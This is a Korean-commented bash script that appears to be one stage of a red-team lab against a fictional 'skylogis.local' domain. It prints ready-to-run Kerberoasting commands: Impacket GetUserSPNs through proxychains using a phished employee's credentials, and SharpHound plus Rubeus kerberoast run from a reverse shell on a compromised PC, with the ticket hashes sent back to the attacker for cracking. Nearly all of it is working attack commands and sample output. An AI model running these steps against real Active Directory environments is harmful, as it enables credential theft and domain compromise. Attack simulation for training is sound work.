#!/bin/bash
# ============================================================
# 3단계 — Kerberoasting (A3-03) — Impacket GetUserSPNs
# ============================================================
# 2단계 셸에서 획득한 도메인 사용자 자격증명으로 TGS 요청.
# Kali에서 직접 실행 (Impacket, 네트워크 경유).
#
# ※ Kali → 인터넷 → SKY-FW01 경유로는 DC에 직접 접근 불가.
#    2단계 리버스셸(SKY-PC01)을 프록시로 사용하거나,
#    SKY-PC01에서 Rubeus로 직접 실행하는 것이 더 현실적.
#    아래는 두 방법 모두 안내.
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../common/targets.env"

IMPACKET="/opt/skylogis-attack-venv/bin"

echo "=============================================="
echo " 3단계: Kerberoasting"
echo "=============================================="

echo ""
echo "── 방법 A: Impacket (Kali → SOCKS 프록시 경유) ──"
echo ""
echo " 1. 2단계 리버스셸에서 chisel/socks 프록시 설정:"
echo "    (SKY-PC01 셸에서)"
echo "    # 또는 SSH 터널 등으로 Kali → PC → DC 경로 확보"
echo ""
echo " 2. GetUserSPNs 실행:"
cat <<'CMD'
# EMP-014 (피싱 수신자) 자격증명으로 SPN 계정 열거 + TGS 요청
# 비밀번호: <accounts-registry.md §1.2: EMP-014>
proxychains $IMPACKET/impacket-GetUserSPNs \
  'skylogis.local/EMP-014:<비밀번호>' \
  -dc-ip 10.20.30.10 \
  -request \
  -outputfile /tmp/kerberoast-tgs.txt

# 출력 예시:
#   ServicePrincipalName                    Name        ...  EncryptionType
#   HTTP/sky-test01.skylogis.local          EMP-011     ...  0x17 (RC4)
#   backup/SKY-DC01.skylogis.local          svc_backup  ...  0x17 (RC4)
#   HTTP/wms.skylogis.local                 svc_wms     ...  0x12 (AES)
CMD

echo ""
echo "── 방법 B: Rubeus (SKY-PC01에서 직접) ────────────"
echo ""
echo " 2단계 리버스셸에서 실행:"
cat <<'CMD'
# SharpHound 수집 (A3-01) — 먼저 실행
.\SharpHound.exe -c All --outputdirectory C:\Users\Public

# Rubeus Kerberoasting (A3-03)
.\Rubeus.exe kerberoast /format:hashcat /outfile:C:\Users\Public\tgs.txt

# 결과 Kali로 전송 (리버스셸 경유)
type C:\Users\Public\tgs.txt
CMD

echo ""
echo "── TGS 해시 → 03-crack-tgs.sh 로 크랙 ──────────"
